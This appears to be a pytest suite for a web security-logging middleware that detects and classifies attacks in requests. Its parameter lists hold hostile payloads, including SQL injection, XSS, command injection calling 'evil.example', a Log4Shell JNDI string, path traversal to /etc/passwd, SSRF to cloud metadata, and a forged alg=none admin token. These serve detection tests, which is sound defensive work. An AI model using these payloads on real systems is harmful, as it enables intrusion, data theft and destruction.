"""
Web security log: one JSON event per request that matters to the SIEM (OWASP detection input)
"""
import base64
import json
import time
from datetime import datetime

import pytest
from fastapi import FastAPI, Request
from fastapi.testclient import TestClient

from app.configs.settings import settings
from app.exceptions.domain import DomainError
from app.main import domain_exception_handler
from app.exceptions.domain import InvalidCredentialsError
from app.middlewares import security_log
from app.middlewares.security_log import MAX_BODY, SecurityLogMiddleware, find_attacks


def b64(data: dict) -> str:
    return base64.urlsafe_b64encode(json.dumps(data).encode()).decode().rstrip("=")


@pytest.fixture
def events(monkeypatch):
    seen: list[dict] = []
    monkeypatch.setattr(security_log, "write_event", seen.append)
    return seen


@pytest.fixture
def client(events):
    app = FastAPI()
    app.add_exception_handler(DomainError, domain_exception_handler)
    app.add_middleware(SecurityLogMiddleware)

    @app.post("/api/auth/login")
    async def login(request: Request):
        request.state.user_id = "user-1"
        raise InvalidCredentialsError("bad")

    @app.api_route("/api/echo", methods=["GET", "POST"])
    async def echo(request: Request):
        return {"size": len(await request.body())}

    @app.post("/api/labs/{lab_id}")
    async def lab(lab_id: str):
        return {}

    @app.get("/api/boom")
    async def boom():
        raise RuntimeError("boom")

    return TestClient(app, raise_server_exceptions=False)


def http(event: dict) -> dict:
    return event["metadata"]["http"]


class TestWhatIsLogged:
    """Security log content"""

    def test_failed_login(self, client, events):
        """Failed login records status, error code, client IP and a pseudonymous user"""
        client.post("/api/auth/login", json={"username": "a@tu.ac.th", "password": "hunter2"})
        (event,) = events
        assert event["eventType"] == "WEB_REQUEST"
        assert event["category"] == "INFRASTRUCTURE"
        assert datetime.fromisoformat(event["_time"]).tzinfo is not None
        assert http(event)["status"] == 401
        assert http(event)["error"] == "invalid_credentials"
        assert http(event)["client_ip"] == "testclient"
        assert http(event)["user"].startswith("anon_")
        assert "hunter2" not in json.dumps(event) and "a@tu.ac.th" not in json.dumps(event)

    def test_benign_read_is_not_logged(self, client, events):
        """Successful reads without an attack are skipped (dashboards poll every few seconds)"""
        assert client.get("/api/echo?page=2").status_code == 200
        assert events == []

    def test_query_values_never_logged(self, client, events):
        """Only query parameter names are logged; a credential in the URL is flagged"""
        client.get("/api/echo?access_token=s3cr3t&q=1")
        (event,) = events
        assert http(event)["params"] == ["access_token", "q"]
        assert http(event)["secret_in_url"] is True
        assert "s3cr3t" not in json.dumps(event)

    def test_pii_masked(self, client, events):
        """Email in the path or in a parameter name is redacted"""
        client.get("/api/missing/a.b@dome.tu.ac.th?a.b@dome.tu.ac.th&eyJhbGciOi&a.b@dome.tu.ac.th=1&page=2")
        assert http(events[0])["params"] == ["?", "page"]
        assert "a.b@dome" not in json.dumps(events)

    def test_unhandled_error(self, client, events):
        """Unhandled exception is recorded as 500 and still reaches the error handler"""
        assert client.get("/api/boom").status_code == 500
        assert http(events[0])["status"] == 500

    def test_body_reaches_the_app_unchanged(self, client, events):
        """Inspecting the body does not consume or cut it, even above the inspection limit"""
        body = json.dumps({"x": "a" * 200_000})
        resp = client.post("/api/echo", content=body, headers={"Content-Type": "application/json"})
        assert resp.json()["size"] == len(body)

    def test_logging_failure_does_not_break_the_request(self, client, monkeypatch):
        """A broken security log never fails a user request"""
        def broken(event):
            raise OSError("disk full")
        monkeypatch.setattr(security_log, "write_event", broken)
        assert client.post("/api/echo", json={}).status_code == 200


class TestAttackDetection:
    """Attack classification"""

    @pytest.mark.parametrize("kind,payload", [
        ("sqli", "' OR 1=1 --"),
        ("sqli", "1 UNION ALL SELECT password FROM users"),
        ("sqli", "1; DROP TABLE users"),
        ("sqli", "1 AND pg_sleep(5)"),
        ("xss", "<script>alert(1)</script>"),
        ("xss", "<img src=x onerror=alert(1)>"),
        ("cmdi", "x; cat /tmp/a"),
        ("cmdi", "$(curl evil.example)"),
        ("traversal", "../../etc/passwd"),
        ("ssrf", "http://169.254.169.254/latest/meta-data/"),
        ("ssrf", "file:///proc/self/environ"),
        ("template", "${jndi:ldap://evil.example/a}"),
        ("template", "{{7*7}}"),
        ("template", "${7*7}"),
        ("template", "{% import os %}"),
        ("sqli", "1 OR 1=1"),
        ("sqli", "' OR true--"),
        ("sqli", "1 UNION/**/SELECT 1"),
        ("cmdi", "x; id"),
        ("cmdi", "x; ls -la"),
        ("cmdi", "$(id)"),
        ("cmdi", "x;/bin/cat y"),
        ("ssrf", "http://192.168.1.1/admin"),
        ("deserialization", "rO0ABXNyABFqYXZhLnV0aWw"),
    ])
    def test_attack_in_query_and_body(self, client, events, kind, payload):
        """Attack payload is classified in the query and in a JSON body"""
        client.get("/api/echo", params={"q": payload})
        client.post("/api/echo", json={"deep": [{"q": payload}]})
        assert [kind in http(e)["attack"] for e in events] == [True, True]

    def test_encoded_payloads(self, client, events):
        """Double URL encoding and JSON unicode escapes do not hide an attack"""
        client.get("/api/echo?q=%252e%252e%252fetc%252fpasswd")
        client.post("/api/echo", content=b'{"q":"\\u003cscript\\u003e"}',
                    headers={"Content-Type": "application/json"})
        assert http(events[0])["attack"] == ["traversal"]
        assert http(events[1])["attack"] == ["xss"]

    @pytest.mark.parametrize("content_type,encoding", [
        ("Application/JSON", "utf-8"), ("application/vnd.api+json", "utf-8"), ("application/json", "utf-16"),
    ])
    def test_json_variants_are_inspected(self, client, events, content_type, encoding):
        """Content type case, +json types and UTF-16 do not skip body inspection"""
        client.post("/api/echo", content=json.dumps({"q": "<script>"}).encode(encoding),
                    headers={"Content-Type": content_type})
        assert http(events[0])["attack"] == ["xss"]

    def test_log4shell_in_user_agent(self, client, events):
        """User-Agent and Referer are inspected too"""
        client.get("/api/echo", headers={"User-Agent": "${jndi:ldap://evil.example/a}"})
        client.get("/api/echo", headers={"Referer": "http://127.0.0.1:5173/"})
        (event,) = events
        assert http(event)["attack"] == ["template"]

    @pytest.mark.parametrize("unit", ["<", "{", "{{", "${", "<a ", "'", "' or ", "; ", "/", "on", "union ", "http://1", "a" * 9])
    def test_hostile_input_is_cheap(self, unit):
        """Regression: 64 KB of repeated text must not stall the event loop"""
        text = (unit * MAX_BODY)[:MAX_BODY]
        start = time.perf_counter()
        find_attacks(text)
        assert time.perf_counter() - start < 0.1

    def test_header_injection(self, client, events):
        """CR/LF in a query value is flagged"""
        client.get("/api/echo?next=x%0d%0aSet-Cookie:a=b")
        assert "crlf" in http(events[0])["attack"]

    def test_malformed_token_does_not_hide_an_attack(self, client, events):
        """Regression: a deeply nested token header must not switch logging off for the request"""
        nested = base64.urlsafe_b64encode(b"[" * 50_000).decode()
        client.get("/api/echo?q=../../etc/passwd", headers={"Authorization": f"Bearer {nested}"})
        assert http(events[0])["attack"] == ["traversal"]

    @pytest.mark.parametrize("carrier", ["header", "cookie", "lowercase"])
    def test_jwt_algorithm_tampering(self, client, events, carrier):
        """Token signed with an unexpected algorithm (alg=none) is flagged"""
        token = f"{b64({'alg': 'none'})}.{b64({'sub': '1', 'role': 'admin'})}."
        sent = (
            {"headers": {"Authorization": f"Bearer {token}"}} if carrier == "header"
            else {"headers": {"Authorization": f"bearer {token}"}} if carrier == "lowercase"
            else {"headers": {"Cookie": f"{settings.ACCESS_TOKEN_COOKIE_NAME}={token}"}}
        )
        client.get("/api/echo", **sent)
        assert http(events[0])["attack"] == ["jwt_tampering"]

    @pytest.mark.parametrize("text", [
        "Select a course and drop by the office",
        "O'Brien and Sons", "R&D; identity", "C:/labs/week1", "50% off = good",
        "http://localhost:5173/auth/callback", "การบ้าน & แลป; ส่งวันศุกร์", "union of sets",
    ])
    def test_normal_text_is_not_an_attack(self, text):
        """Ordinary text does not trigger a classification"""
        assert find_attacks(text) == []

    def test_lab_content_body_is_not_inspected(self, client, events):
        """Lab material legitimately contains SQL and shell, so its body is skipped"""
        client.post("/api/labs/1", json={"doc": "'; DROP TABLE users; cat /etc/passwd"})
        assert http(events[0])["attack"] == []
        client.post("/api/labs/1?q=../../etc/passwd", json={})
        assert http(events[1])["attack"] == ["traversal"]


class TestLogFile:
    """Log file output"""

    def test_disabled_by_default(self):
        """Without SECURITY_LOG_PATH the middleware is not installed"""
        from app.main import app
        assert settings.model_fields["SECURITY_LOG_PATH"].default == ""
        assert SecurityLogMiddleware not in [m.cls for m in app.user_middleware]

    def test_writes_one_json_line(self, tmp_path):
        """Each event is one JSON line, so a newline in the data cannot forge an event"""
        path = tmp_path / "security.jsonl"
        security_log.open_log(str(path))
        try:
            security_log.write_event({"message": "a\nb"})
        finally:
            for handler in list(security_log.security_logger.handlers):
                handler.close()
                security_log.security_logger.removeHandler(handler)
        assert [json.loads(line) for line in path.read_text(encoding="utf-8").splitlines()] == [{"message": "a\nb"}]
